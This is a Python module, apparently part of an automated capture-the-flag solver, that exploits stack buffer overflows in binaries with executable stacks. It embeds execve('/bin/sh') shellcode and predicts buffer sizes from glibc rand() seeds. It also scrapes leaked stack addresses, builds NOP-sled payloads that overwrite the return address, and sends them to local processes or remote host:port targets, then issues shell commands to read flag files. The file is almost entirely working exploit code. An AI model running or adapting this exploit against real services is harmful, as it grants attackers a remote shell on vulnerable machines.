from __future__ import annotations

import base64
import inspect
import json
import platform
import re
import socket
import struct
import textwrap
import time
from dataclasses import dataclass, field
from pathlib import Path

from triage_web.analysis import build_known_calls, overflow_sites
from triage_web.autopwn.runner import extract_flags, run_script
from triage_web.engine import Disassembler
from triage_web.loader import BinaryLoader

_DELTAS: tuple[int, ...] = (0, -1, 1, -2, 2)
_EXECVE_SH_SC = bytes.fromhex(
    "6a6848b82f62696e2f2f2f73504889e768726901018134240101010131f6566a085e4801e6564889e631d26a3b580f05"
)
_SHELL_PROBE = b"cat flag flag.txt flag* 2>/dev/null; id; ls\n"
_DRIVER_MARKER = "__STACKLEAK_RESULT__"
_BOF_SINKS = {"gets", "strcpy", "strcat", "sprintf", "scanf", "read", "recv", "fread", "fgets", "memcpy"}
_LEAK_FMT_RE = re.compile(r"%(?:p|ll?[ux]|l?u)")


@dataclass
class StackLeakResult:
    ok: bool
    flag: str | None = None
    reason: str = ""
    io_log: list[str] = field(default_factory=list)


def _align8(n: int) -> int:
    return (n + 7) & ~7


def _align16(n: int) -> int:
    return (n + 15) & ~15


def _glibc_rand_seq(seed: int, count: int) -> list[int]:
    state = [0] * (344 + max(count, 1))
    state[0] = seed & 0x7FFFFFFF
    for i in range(1, 31):
        hi, lo = divmod(state[i - 1], 127773)
        word = 16807 * lo - 2836 * hi
        if word < 0:
            word += 2147483647
        state[i] = word
    for i in range(31, 34):
        state[i] = state[i - 31]
    for i in range(34, len(state)):
        state[i] = (state[i - 31] + state[i - 3]) & 0xFFFFFFFF
    return [state[i] >> 1 for i in range(344, 344 + count)]


def predicted_sizes(
    seed: int, *, draws: int = 1, modulo: int = 125, scale: int = 8, deltas: tuple[int, ...] = _DELTAS
) -> dict[int, int]:
    return {d: (_glibc_rand_seq(seed + d, draws)[draws - 1] % modulo) * scale for d in deltas}


def _find_leak(text: str) -> tuple[int, int] | None:
    hits: list[tuple[int, int]] = []
    for pat in (r"0x[0-9a-fA-F]{8,12}", r"\b\d{10,18}\b"):
        for m in re.finditer(pat, text):
            raw = m.group(0)
            val = int(raw, 16) if raw.startswith("0x") else int(raw)
            if 0x7F0000000000 <= val <= 0x7FFFFFFFFFFF:
                hits.append((val, m.end()))
    return max(hits, key=lambda h: h[1]) if hits else None


def extract_leak(text: str) -> int | None:
    hit = _find_leak(text)
    return None if hit is None else hit[0]


def build_payload(leak: int, slot_off: int, shellcode: bytes, slide: int = 0x10) -> bytes:
    sled = b"\x90"
    if slot_off < len(shellcode) + 8:
        raise ValueError(f"slot {slot_off} too small for {len(shellcode)}B shellcode + pointer")
    ptr = struct.pack("<Q", leak + slide)
    if b"\n" in ptr:
        raise ValueError("newline byte in return address")
    if b"\n" in shellcode:
        raise ValueError("newline byte in shellcode")
    return sled * (slot_off - len(shellcode)) + shellcode + ptr


def build_universal_payload(
    leak: int, shellcode: bytes, slide: int = 0x10, head_min: int = 0x40, max_slot: int = 0x430
) -> bytes:
    sled = b"\x90"
    ptr = struct.pack("<Q", leak + slide)
    if b"\n" in ptr:
        raise ValueError("newline byte in return address")
    if b"\n" in shellcode:
        raise ValueError("newline byte in shellcode")
    head_len = max(_align8(0x20 + len(shellcode)), head_min)
    if max_slot <= head_len or (max_slot - head_len) % 8:
        raise ValueError("bad universal payload bounds")
    head = sled * 0x20 + shellcode + sled * (head_len - 0x20 - len(shellcode))
    tail = ptr * ((max_slot - head_len) // 8)
    return head + tail


def static_recon(path: str) -> dict:
    ldr = BinaryLoader(path)
    try:
        info = ldr.get_info()
        flags = ""
        for seg in ldr.get_segments():
            if seg.get("type") == "PT_GNU_STACK":
                flags = seg.get("flags", "")
                break
        imports = {imp.get("name", "") for imp in ldr.get_imports()}
        strings = ldr.get_strings(min_len=4)
        sites: list[dict] = []
        try:
            disasm = Disassembler(arch=info["arch"], bits=info["bits"])
            sites = overflow_sites(ldr, disasm, build_known_calls(ldr), info["bits"] == 64)
        except Exception:
            sites = []
    finally:
        ldr.close()
    fmt_hits = sorted({s for s in strings if _LEAK_FMT_RE.search(s)})
    return {
        "gnu_stack_flags": flags,
        "exec_stack": bool(flags) and all(c in flags.upper() for c in "RWX"),
        "bof_sinks": sorted(imports & _BOF_SINKS),
        "overflow_sites": sites,
        "leak_format_strings": fmt_hits[:16],
        "leak_likely": bool(fmt_hits) and bool(sites),
        "info": info,
    }


def _tube_recv(tube, timeout_s: float) -> bytes:
    try:
        return tube.recv(timeout=timeout_s)
    except (EOFError, OSError):
        return b""


def _tube_send(tube, data: bytes) -> None:
    try:
        tube.send(data)
    except (EOFError, OSError):
        pass


class _SockTube:
    def __init__(self, host: str, port: int, connect_timeout: float = 10.0):
        self.sock = socket.create_connection((host, port), timeout=connect_timeout)

    def recv(self, timeout: float) -> bytes:
        self.sock.settimeout(timeout)
        try:
            return self.sock.recv(65536)
        except TimeoutError:
            return b""

    def send(self, data: bytes) -> None:
        self.sock.sendall(data)

    def close(self) -> None:
        self.sock.close()


def _exploit_round(tube, shellcode, followup, size_hint, retaddr_pad, deadline, probe, flag_check):
    transcript = bytearray()
    log = []
    leak = None
    idle = 0.0
    while time.monotonic() < deadline and idle < 6.0:
        chunk = _tube_recv(tube, 1.0)
        if chunk:
            idle = 0.0
            transcript.extend(chunk)
            log.append(chunk.decode("utf-8", "replace"))
        else:
            idle += 1.0
        leak = _find_leak(transcript.decode("latin-1"))
        if leak is not None:
            break
    if leak is None:
        return b"", log
    payload = None
    if size_hint is not None:
        try:
            payload = build_payload(leak[0], _align16(size_hint) + retaddr_pad, shellcode)
        except ValueError:
            payload = None
    if payload is None:
        try:
            payload = build_universal_payload(leak[0], shellcode)
        except ValueError:
            return b"", log
    _tube_send(tube, payload + b"\n")
    _tube_send(tube, followup)
    caps = (1.5, 3.0)
    for i, cap in enumerate(caps):
        if i:
            _tube_send(tube, probe)
        quiet = 0.0
        while time.monotonic() < deadline and quiet < cap:
            chunk = _tube_recv(tube, 0.5)
            if chunk:
                quiet = 0.0
                transcript.extend(chunk)
                log.append(chunk.decode("utf-8", "replace"))
            else:
                quiet += 0.5
            if flag_check(bytes(transcript)):
                return bytes(transcript), log
        if flag_check(bytes(transcript)):
            return bytes(transcript), log
    return bytes(transcript), log


def _local_main(args):
    from pwn import context, process

    context.log_level = "error"
    shellcode = bytes.fromhex(args["shellcode_hex"])
    followup = bytes.fromhex(args["followup_hex"])
    probe = bytes.fromhex(args["probe_hex"])
    flag_re = re.compile(r"[A-Za-z0-9_]{2,32}\{[^{}\n]{4,160}\}")
    deadline = time.monotonic() + args["timeout"]
    plan = list(args["size_hints"]) + [None] * args["universal_rounds"]
    transcript = bytearray()
    io_log = []
    stopped = "exhausted"

    def flag_hit(blob):
        return bool(flag_re.search(blob.decode("utf-8", "replace")))

    for idx, size_hint in enumerate(plan):
        if time.monotonic() >= deadline:
            stopped = "deadline"
            break
        io_log.append(f"--- round {idx} size_hint={size_hint} ---")
        tube = None
        try:
            tube = process([args["exe"]], cwd=args["cwd"])
            data, log = _exploit_round(
                tube, shellcode, followup, size_hint, args["retaddr_pad"], deadline, probe, flag_hit
            )
        except Exception as exc:
            io_log.append(f"round failed: {exc!r}")
            stopped = "error"
            continue
        finally:
            if tube is not None:
                try:
                    tube.close()
                except Exception as exc:
                    io_log.append(f"tube close: {exc!r}")
        transcript.extend(data)
        io_log.extend(log)
        if flag_hit(data):
            stopped = "flag"
            break
    print(
        args["marker"]
        + json.dumps(
            {
                "transcript": base64.b64encode(bytes(transcript)).decode(),
                "io_log": io_log[-400:],
                "stopped": stopped,
            }
        )
    )


def _remote_main(args):
    shellcode = bytes.fromhex(args["shellcode_hex"])
    followup = bytes.fromhex(args["followup_hex"])
    probe = bytes.fromhex(args["probe_hex"])
    flag_re = re.compile(r"[A-Za-z0-9_]{2,32}\{[^{}\n]{4,160}\}")
    deadline = time.monotonic() + args["timeout"]
    plan = list(args["size_hints"]) + [None] * args["universal_rounds"]
    transcript = bytearray()
    io_log = []
    stopped = "exhausted"

    def flag_hit(blob):
        return bool(flag_re.search(blob.decode("utf-8", "replace")))

    for idx, size_hint in enumerate(plan):
        if time.monotonic() >= deadline:
            stopped = "deadline"
            break
        io_log.append(f"--- round {idx} size_hint={size_hint} ---")
        try:
            tube = _SockTube(args["host"], args["port"])
        except OSError as exc:
            io_log.append(f"connect failed: {exc!r}")
            stopped = "connect"
            continue
        try:
            data, log = _exploit_round(
                tube, shellcode, followup, size_hint, args["retaddr_pad"], deadline, probe, flag_hit
            )
        except Exception as exc:
            io_log.append(f"round failed: {exc!r}")
            stopped = "error"
            continue
        finally:
            try:
                tube.close()
            except Exception as exc:
                io_log.append(f"tube close: {exc!r}")
        transcript.extend(data)
        io_log.extend(log)
        if flag_hit(data):
            stopped = "flag"
            break
    print(
        args["marker"]
        + json.dumps(
            {
                "transcript": base64.b64encode(bytes(transcript)).decode(),
                "io_log": io_log[-400:],
                "stopped": stopped,
            }
        )
    )


_DRIVER_SHARED = (
    _find_leak,
    _align8,
    _align16,
    build_payload,
    build_universal_payload,
    _tube_recv,
    _tube_send,
    _exploit_round,
)


def _driver_src(header: str, extra_fns: tuple, bootstrap: str) -> str:
    parts = [header]
    for fn in (*_DRIVER_SHARED, *extra_fns):
        parts.append(textwrap.dedent(inspect.getsource(fn)))
        parts.append("\n\n")
    parts.append(bootstrap)
    return "".join(parts)


def _local_driver_src() -> str:
    header = "import base64, json, os, re, struct, time\n\n\n"
    return _driver_src(header, (_local_main,), "_local_main(json.loads(os.environ['TRIAGE_STACKLEAK']))\n")


def _remote_driver_src() -> str:
    header = "import base64, json, os, re, socket, struct, time\n\n\n"
    return _driver_src(header, (_SockTube, _remote_main), "_remote_main(json.loads(os.environ['TRIAGE_STACKLEAK']))\n")


def _parse_driver_output(stdout: str) -> dict | None:
    idx = stdout.find(_DRIVER_MARKER)
    if idx < 0:
        return None
    line = stdout[idx + len(_DRIVER_MARKER) :].split("\n", 1)[0].strip()
    try:
        blob = json.loads(line)
    except json.JSONDecodeError:
        return None
    return blob if isinstance(blob, dict) else None


def _solve_local(
    path, shellcode, flag_pattern, followup, timeout, seed, retaddr_pad, draws, modulo, scale, universal_rounds
) -> StackLeakResult:
    if platform.system() != "Linux":
        return StackLeakResult(False, reason="no Linux runtime for local ELF execution")
    base_seed = int(time.time()) if seed is None else seed
    args = {
        "marker": _DRIVER_MARKER,
        "exe": str(Path(path).resolve()),
        "cwd": str(Path(path).resolve().parent),
        "shellcode_hex": shellcode.hex(),
        "followup_hex": followup.hex(),
        "probe_hex": _SHELL_PROBE.hex(),
        "size_hints": [predicted_sizes(base_seed, draws=draws, modulo=modulo, scale=scale)[d] for d in _DELTAS],
        "retaddr_pad": retaddr_pad,
        "universal_rounds": universal_rounds,
        "timeout": timeout,
    }
    res = run_script(_local_driver_src(), timeout=timeout + 45.0, env={"TRIAGE_STACKLEAK": json.dumps(args)})
    stdout = (res.stdout or b"").decode("utf-8", "replace")
    blob = _parse_driver_output(stdout)
    if blob is None:
        if res.timed_out:
            reason = "driver timed out"
        else:
            reason = res.note or f"driver produced no result (rc={res.returncode})"
        return StackLeakResult(False, reason=reason, io_log=[(res.stderr or b"").decode("utf-8", "replace")[-2000:]])
    data = base64.b64decode(blob.get("transcript", ""))
    io_log = list(blob.get("io_log", []))
    io_log.append(f"driver stopped: {blob.get('stopped', '?')}")
    flags = extract_flags(data, flag_pattern)
    if flags:
        return StackLeakResult(True, flags[0], "", io_log)
    return StackLeakResult(False, reason=f"no flag after rounds ({len(data)}B output)", io_log=io_log)


def _solve_remote(
    host, port, shellcode, flag_pattern, followup, timeout, seed, retaddr_pad, draws, modulo, scale, universal_rounds
) -> StackLeakResult:
    base_seed = int(time.time()) if seed is None else seed
    plan = [predicted_sizes(base_seed, draws=draws, modulo=modulo, scale=scale)[d] for d in _DELTAS]
    plan += [None] * universal_rounds
    io_log: list[str] = []
    transcript = bytearray()
    reason = ""
    deadline = time.monotonic() + timeout

    def has_flag(data: bytes) -> bool:
        return bool(extract_flags(data, flag_pattern))

    for idx, size_hint in enumerate(plan):
        if time.monotonic() >= deadline:
            reason = "timeout before all rounds"
            break
        io_log.append(f"--- round {idx} size_hint={size_hint} ---")
        try:
            tube = _SockTube(host, port)
        except OSError as exc:
            reason = f"{host}:{port}: {exc}"
            io_log.append(reason)
            continue
        data: bytes = b""
        log: list[str] = []
        try:
            data, log = _exploit_round(
                tube, shellcode, followup, size_hint, retaddr_pad, deadline, _SHELL_PROBE, has_flag
            )
        except OSError as exc:
            reason = f"{host}:{port}: {exc}"
            io_log.append(reason)
        finally:
            tube.close()
        transcript.extend(data)
        io_log.extend(log)
        flags = extract_flags(bytes(transcript), flag_pattern)
        if flags:
            return StackLeakResult(True, flags[0], "", io_log)
    return StackLeakResult(False, reason or "no flag in target output", io_log=io_log)


def solve_stack_leak(
    path: str,
    *,
    host: str | None = None,
    port: int | None = None,
    shellcode: bytes | None = None,
    flag_pattern: str | None = None,
    followup_line: bytes = b"s\n",
    timeout: float = 90.0,
    seed: int | None = None,
    retaddr_pad: int = 0x38,
    draws: int = 1,
    modulo: int = 125,
    scale: int = 8,
    universal_rounds: int = 3,
) -> StackLeakResult:
    sc = _EXECVE_SH_SC if shellcode is None else shellcode
    if Path(path).exists():
        try:
            recon = static_recon(path)
        except Exception as exc:
            if host is None:
                return StackLeakResult(False, reason=f"static recon failed: {exc!r}")
        else:
            if not recon["exec_stack"]:
                return StackLeakResult(
                    False,
                    reason=f"GNU_STACK not RWE (flags={recon['gnu_stack_flags']!r})",
                    io_log=[json.dumps(recon, default=str)[:4000]],
                )
    if host is not None and port is not None:
        return _solve_remote(
            host,
            port,
            sc,
            flag_pattern,
            followup_line,
            timeout,
            seed,
            retaddr_pad,
            draws,
            modulo,
            scale,
            universal_rounds,
        )
    return _solve_local(
        path, sc, flag_pattern, followup_line, timeout, seed, retaddr_pad, draws, modulo, scale, universal_rounds
    )
